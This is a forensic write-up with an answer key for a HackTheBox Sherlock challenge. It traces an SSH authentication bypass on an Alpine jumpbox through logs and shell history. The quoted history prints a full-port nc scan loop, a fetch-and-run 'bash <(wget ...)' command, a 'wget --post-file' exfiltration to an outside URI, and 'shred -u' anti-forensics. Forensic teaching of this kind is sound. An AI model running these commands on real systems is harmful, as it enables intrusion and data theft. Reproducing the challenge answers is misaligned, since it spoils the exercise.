---
title: "HackTheBox — SSHole (Sherlock)"
machine: "SSHole"
image: /machines/sshole.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Easy"
os: "Linux"
date: "2026-12-21"
tags: ["sherlock", "dfir", "linux", "alpine", "openssh", "musl", "cve-2026-123158", "authentication-bypass", "persistence"]
summary: "A Very Easy Alpine Linux DFIR Sherlock: a locked adminsvc account with * in /etc/shadow is abused through CVE-2026-123158, then the attacker scans 192.168.18.0/24 and exfiltrates /tmp/.devenv to https://devv.coding.eu/process."
---

## Overview

**SSHole** is a Very Easy Linux DFIR Sherlock. The evidence is a pulled root filesystem from a misconfigured Alpine jumpbox called `dev-jumpbox`. At first glance it looks like a routine admin server: root logged in from the local network, cron ran every 15 minutes, and `adminsvc` had a shell.

The interesting account is `adminsvc`. Its `/etc/shadow` entry is `*` — the BSD locked-account marker — so it should never accept a password. Yet `auth.log`/`messages` records a failed password followed three seconds later by an accepted password for `adminsvc` on the **same connection**. That is the signature of **CVE-2026-123158** (“sshole”) on an OpenSSH build using **musl libc**: a password longer than musl's 256-byte crypt limit makes `crypt()` return `"*"`, which matches the locked shadow field. OpenSSH borrows a `$6$` salt from another account when the stored hash is too short, and on the second attempt on one SSH transport the comparison succeeds.

Once inside `adminsvc`, the `.ash_history` tells the rest: a full-port scan of the internal `192.168.18.0/24` developer network, discovery of two internal hosts, download of a script, and an HTTPS exfiltration of `/tmp/.devenv` via `wget --post-file`, followed by `shred -u` to wipe the staged file.

## Answers at a glance

| # | Task | Answer |
|---|---|---|
| 1 | Linux distribution name and version | `Alpine Linux 3.24.3` |
| 2 | CVE abused for access | `CVE-2026-123158` |
| 3 | When the attacker exploited the vulnerability (UTC) | `2026-11-06 11:27:08` |
| 4 | User account abused by the attacker | `adminsvc` |
| 5 | String value causing the authentication bypass | `*` |
| 6 | Command used to scan the reachable network | `for ip in {1..254}; do nc -zvw 1 192.168.18.$ip 1-65535 2>&1 | grep -E "succeeded|open"; done` |
| 7 | Exfiltration URI | `https://devv.coding.eu/process` |

## Artifact and integrity

The Sherlock archive is `SSHole.zip` (password `hacktheblue`). Hashes from the live artifact:

```text
0fafbe2371c6f80b788d3c682c8a4c0603c37e4c2254e5c1da01bc22a23273e6  SSHole.zip
eec78e933024eda72eefd580bd40bfce1e1f895535b58a51943c50ec3dcead27  etc/os-release
6073cd17b44a99570f31dba765823e4a888d75802de709249b5d0e8bb313fdcd  etc/shadow
86a8784511dc7031860d0ddb3cd6419a1eb275fa1d031760400aa3cccf927686  etc/passwd
34def38dd4805757dc73b34027124f9037bae663e945557c2aeee5f6302d5040  home/adminsvc/.ash_history
0dd4fd29361fd4a0cf876569607291edc0df34f899f8f774676c87a0de15ab7c  home/adminsvc/scanreport.txt
f6b35c9f903ac96fef2db0fe05ce4e0fcf79c9d9c1b85afd8d8d6fd35cc2bc9c  root/.ash_history
5fdaf25b456913471472024a5e967685e3b72fbb712b8f3768d8f462cebfbb7c  var/log/messages
```

> The official PDF hosted on HTB lists a different archive-level SHA-256 (`6b5198…73ae`) for `SSHole.zip`; the ZIP pulled during this run hashes to `0fafbe…73e6`. The extracted evidence files above are the stable anchors for comparing copies.

Extract:

```bash
mkdir sshole && cd sshole
7z x -p'hacktheblue' ../SSHole.zip
find SSHole -maxdepth 3 -type f | sort
```

The archive contains a selected root filesystem: configuration under `etc/`, histories in `root/` and `home/adminsvc/`, and logs in `var/log/`.

## 1. Distribution and version (Task 1)

The standard identity files are present:

```bash
cat SSHole/etc/os-release
cat SSHole/etc/alpine-release
```

```text
NAME="Alpine Linux"
ID=alpine
VERSION_ID=3.24.3
PRETTY_NAME="Alpine Linux v3.24"
...
3.24.3
```

`var/log/apk.log` independently confirms the Alpine boot/package timestamps and version family (`apk-tools 3.0.8-r0`, `openssh`, `doas 6.8.2-r8`).

- **Task 1 — distribution and version:** `Alpine Linux 3.24.3`

## 2. Locked account and the CVE (Tasks 2, 4–5)

Inspect local accounts and password storage:

```bash
grep -E '^(root|adminsvc):' SSHole/etc/passwd SSHole/etc/shadow
```

```text
/etc/passwd:root:x:0:0:root:/root:/bin/sh
/etc/passwd:adminsvc:x:1000:1000:adminsvc:/home/adminsvc:/bin/sh

/etc/shadow:root:$6$f4XOlG/We5wpezjh$Bep5mZyr76NljQ2vWEEw6sanaOal4KEZb9skOuUtAvp5DG8y0QgVnuGEWo4blYqP.XvnwYIm.8.pIX7C6ljiR1:20763:0:::::
/etc/shadow:adminsvc:*:20763:0:99999:7:::
```

`adminsvc` is UID/GID `1000`, in the `wheel` group, with a shell `/bin/sh` — but its shadow password field is `*`. That normally disables password authentication.

The sshd configuration allows password authentication and root login:

```bash
grep -Ev '^\s*(#|$)' SSHole/etc/ssh/sshd_config
```

```text
PermitRootLogin yes
PubkeyAuthentication yes
AuthorizedKeysFile .ssh/authorized_keys
PasswordAuthentication yes
AllowTcpForwarding no
GatewayPorts no
X11Forwarding no
Subsystem sftp internal-sftp
```

On Alpine/musl, OpenSSH before the fix is vulnerable to **CVE-2026-123158**. The chain is:

1. `/etc/shadow` stores `*` for locked accounts.
2. musl's `crypt()` returns the string `"*"` on failure instead of `NULL`.
3. musl caps SHA-256/512 password input at 256 bytes; a password longer than that makes `crypt()` return `"*"`.
4. OpenSSH's CVE-2016-6210 fix makes `pick_salt()` borrow a valid `$6$` salt from another account when the target's stored field is too short to be a salt.
5. On the first password attempt, `getspnam()`'s static buffer is overwritten while looking for a salt donor, so the check fails. On the second attempt on the **same SSH transport**, the borrowed salt is cached and `shadow_pw()` reloads `*` from a fresh lookup — `strcmp(crypt(overlong_password, salt), "*")` succeeds.

The vulnerable account is `adminsvc`; the value that causes the bypass is the literal asterisk `*` from `/etc/shadow`.

- **Task 2 — CVE ID:** `CVE-2026-123158`
- **Task 4 — abused account:** `adminsvc`
- **Task 5 — bypass string value:** `*`

## 3. Exploitation timestamp (Task 3)

Read the auth events from `/var/log/messages`:

```bash
grep -nE 'adminsvc|192\.168|Failed password|Accepted password' SSHole/var/log/messages
```

The exploit is the pair on `192.168.72.1`, same sshd session PID `4852` and same client port `61351`:

```text
66:Nov  6 11:27:05 dev-jumpbox auth.info sshd-session[4852]: Failed password for adminsvc from 192.168.72.1 port 61351 ssh2
67:Nov  6 11:27:08 dev-jumpbox auth.info sshd-session[4852]: Accepted password for adminsvc from 192.168.72.1 port 61351 ssh2
```

The first attempt is the required failed lookup; the second attempt is the successful bypass and session establishment. The log omits the year; `var/log/apk.log` and the filesystem timestamps anchor the capture to **2026-11-06**.

```text
2026-11-06 11:27:08
```

- **Task 3 — vulnerability exploited at:** `2026-11-06 11:27:08`

## 4. Post-exploitation: internal scan (Task 6)

The `adminsvc` shell history gives the attacker's exact commands:

```bash
nl -ba SSHole/home/adminsvc/.ash_history
```

```text
1  ls -la
2  for ip in {1..254}; do nc -zvw 1 192.168.18.$ip 1-65535 2>&1 | grep -E "succeeded|open"; done
3  vi scanreport.txt
4  cat scanreport.txt
5  bash <(wget -qO- https://raw.githubusercontent.com/papinyurii33/devscripts/refs/heads/main/setup.sh)
6  ls -la /tmp
7  ls -l /tmp/.devenv
8  wget --post-file=/tmp/.devenv -O- https://devv.coding.eu/process
9  shred -u /tmp/.devenv
10 exit
```

The scan loops over every address in `192.168.18.0/24` and runs `nc` with a 1-second timeout against all 65,535 ports, filtering for succeeded/open results. The output was saved to `scanreport.txt`:

```bash
cat SSHole/home/adminsvc/scanreport.txt
```

```text
192.168.18.5 443 445 3389
192.168.18.23 88 139 445 3389 6801 54321
```

`.5` exposes web/SMB/RDP; `.23` exposes Kerberos, NetBIOS/SMB, RDP, plus two high ports. The attacker then pulled `setup.sh` from the GitHub repository referenced in the history (`papinyurii33/devscripts`) and executed it in-process with `bash <(wget -qO- ...)`.

- **Task 6 — scanning command:**

```bash
for ip in {1..254}; do nc -zvw 1 192.168.18.$ip 1-65535 2>&1 | grep -E "succeeded|open"; done
```

## 5. Staging and exfiltration (Task 7)

The same history shows the next steps:

```text
ls -la /tmp
ls -l /tmp/.devenv
wget --post-file=/tmp/.devenv -O- https://devv.coding.eu/process
shred -u /tmp/.devenv
exit
```

The attacker staged data in the hidden path `/tmp/.devenv`, posted the file directly in the body of an HTTP POST using `wget --post-file=...` to the URI below, then overwrote and unlinked the staging file with `shred -u`. The archive no longer contains `/tmp/.devenv` because it was shredded after upload.

- **Task 7 — exfiltration URI:** `https://devv.coding.eu/process`

## Defensive takeaways

- **Patch OpenSSH on musl systems for CVE-2026-123158.** A locked account is not a safe account when `sshd` accepts password authentication and musl's `crypt()` treats overlong keys as `"*"`.
- **Prefer `!` or a disabled shell for service accounts**, and avoid permitting password authentication for accounts that should never log in interactively. An `adminsvc` account with `/bin/sh`, password auth enabled, and `*` in shadow is the exact precondition for this bypass.
- **Alert on failed-then-succeeded password authentication on the same SSH session/port.** The 11:27:05 → 11:27:08 pair is a clear CVE-2026-123158 signature, not a normal user typo.
- **Review shell history for ingress tool transfer and staging.** `bash <(wget -qO- ...)` is a fileless delivery pattern; `wget --post-file` is a one-step exfiltration primitive, and `shred -u` is anti-forensics evidence.
- **Segment and monitor egress from jumpboxes.** A workstation-facing jumpbox should not be able to reach arbitrary external URIs such as `devv.coding.eu` or raw GitHub content; egress allow-lists and DNS/proxy logging would expose both the download and the POST.
- **Containment:** disable password authentication, rotate any credentials exposed to `adminsvc`, remove unauthorized `adminsvc` access, block the external URI/domain and review `192.168.18.5` and `192.168.18.23` for follow-on activity.

## References

- HackTheBox Sherlock — SSHole: <https://app.hackthebox.com/sherlocks/SSHole>
- CVE-2026-123158 — OpenSSH/musl password authentication bypass (sshole)
- MITRE ATT&CK — T1110 Password Guessing / T1048 Exfiltration Over Alternative Protocol
